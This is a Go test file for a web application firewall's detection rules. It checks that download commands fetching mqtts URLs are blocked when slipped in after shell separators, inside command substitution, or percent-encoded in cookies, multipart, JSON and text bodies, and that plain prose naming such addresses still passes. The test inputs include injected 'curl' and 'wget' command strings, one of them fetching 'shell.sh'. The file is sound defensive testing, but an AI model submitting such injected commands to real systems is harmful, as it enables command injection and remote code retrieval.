package app

import (
	"bytes"
	"context"
	"mime/multipart"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"strings"
	"testing"
)

// TestDownloadCommandSchemeSecureSpellingsBlocked covers the download-command
// rules of the detection pack (600110, class shell-commands, and 600193,
// class value-start-commands) for the secure spelling of the message-queue
// transfer scheme: a download command that fetches a URL in that spelling —
// at the start of a value or behind a shell separator, plain or
// percent-encoded in a placement no parser decodes — must reach the blocking
// evaluation in Block mode through the pack's anomaly-score contribution.
func TestDownloadCommandSchemeSecureSpellingsBlocked(t *testing.T) {
	t.Parallel()
	a, runtime, options := packRuntime(t)
	for name, test := range map[string]struct {
		contentType, body string
		headers           map[string]string
	}{
		"secure scheme at value start":  {beaconType, "curl mqtts://example.com/a", nil},
		"secure scheme with options":    {beaconType, "curl -o /tmp/x mqtts://example.com/a", nil},
		"secure scheme upper case":      {beaconType, "CURL MQTTS://EXAMPLE.COM/A", nil},
		"secure scheme in json":         {"application/json", `{"data":"curl mqtts://example.com/shell.sh"}`, nil},
		"secure scheme in cookie":       {beaconType, "value", map[string]string{"Cookie": "data=curl%20mqtts%3A%2F%2Fexample.com%2Fa"}},
		"secure scheme after semicolon": {beaconType, "a;curl mqtts://example.com/a", nil},
		"secure scheme after pipe":      {beaconType, "x|wget mqtts://example.com/a", nil},
		"secure scheme in substitution": {beaconType, "run $(curl mqtts://example.com/a)", nil},
		"secure scheme in backticks":    {beaconType, "run `curl mqtts://example.com/a`", nil},
		"separator upper case":          {beaconType, "a;CURL MQTTS://EXAMPLE.COM/A", nil},
		"separator with options":        {beaconType, "a;curl -s --max-time 5 mqtts://example.com/a", nil},
	} {
		result, blocked := inspectBeaconWith(a, runtime, options, beaconRequest(test.contentType, test.body, test.headers))
		if !blocked {
			t.Errorf("%s: the value reached the application (rules %v, inspection %q)", name, result.RuleIDs, result.Inspection)
			continue
		}
		packHit := false
		for _, id := range result.RuleIDs {
			packHit = packHit || detectionPackBand(id)
		}
		if !packHit {
			t.Errorf("%s: blocked without a pack rule (rules %v)", name, result.RuleIDs)
		}
	}
}

// TestDownloadCommandSchemeSecureSpellingsEncodedPlacements pins the same
// shapes in the placements no request parser percent-decodes: multipart parts,
// JSON strings and text bodies carrying the already-encoded value.
func TestDownloadCommandSchemeSecureSpellingsEncodedPlacements(t *testing.T) {
	t.Parallel()
	a, runtime, options := packRuntime(t)
	shapes := map[string]string{
		"secure scheme at value start":  "curl mqtts://example.com/a",
		"secure scheme after separator": "a;curl mqtts://example.com/a",
		"separator upper case":          "a;CURL MQTTS://EXAMPLE.COM/A",
	}
	placements := map[string]func(encoded string) (string, string){
		"multipart": func(encoded string) (string, string) {
			var body bytes.Buffer
			w := multipart.NewWriter(&body)
			fw, e := w.CreateFormField("payload")
			if e != nil {
				t.Fatal(e)
			}
			if _, e = fw.Write([]byte(encoded)); e != nil {
				t.Fatal(e)
			}
			if e = w.Close(); e != nil {
				t.Fatal(e)
			}
			return body.String(), w.FormDataContentType()
		},
		"json": func(encoded string) (string, string) {
			return `{"payload":"` + encoded + `"}`, "application/json"
		},
		"text": func(encoded string) (string, string) {
			return "payload=" + encoded, beaconType
		},
	}
	for name, payload := range shapes {
		encoded := url.PathEscape(payload)
		for placement, build := range placements {
			body, contentType := build(encoded)
			r := httptest.NewRequestWithContext(context.Background(), "POST", "http://heldout.test/submit", strings.NewReader(body))
			r.Header.Set("Content-Type", contentType)
			r.Header.Set("User-Agent", "Aegis-efficacy-heldout/1.0")
			r.Header.Set("Accept", "text/html")
			result, blocked, _ := a.inspectManaged(runtime, options, r, netip.MustParseAddr("198.51.100.1"), true)
			if !blocked {
				t.Errorf("%s in %s: the value reached the application (rules %v)", name, placement, result.RuleIDs)
				continue
			}
			packHit := false
			for _, id := range result.RuleIDs {
				packHit = packHit || detectionPackBand(id)
			}
			if !packHit {
				t.Errorf("%s in %s: blocked without a pack rule (rules %v)", name, placement, result.RuleIDs)
			}
		}
	}
}

// TestDownloadCommandSchemeSecureSpellingsProseAllowed pins the prose the
// widened rules must keep passing: sentences that name an address in the
// secure spelling without a download command in front of the URL.
func TestDownloadCommandSchemeSecureSpellingsProseAllowed(t *testing.T) {
	t.Parallel()
	a, runtime, options := packRuntime(t)
	for name, test := range map[string]struct {
		contentType, body string
	}{
		"address in a sentence":   {beaconType, "The broker publishes telemetry over mqtts://example.com/feeds"},
		"tool then address":       {beaconType, "Download it with curl, then read mqtts://example.com/a for the details"},
		"address after semicolon": {beaconType, "Fetch the manual with wget; mqtts://example.com/a is its address"},
		"plain spelling sentence": {beaconType, "The sensor reads mqtt://example.com/feeds over the plain protocol"},
	} {
		result, blocked := inspectBeaconWith(a, runtime, options, beaconRequest(test.contentType, test.body, nil))
		if blocked {
			t.Errorf("%s: prose refused (rules %v, waived %v)", name, result.RuleIDs, result.ProseWaived)
		}
	}
}
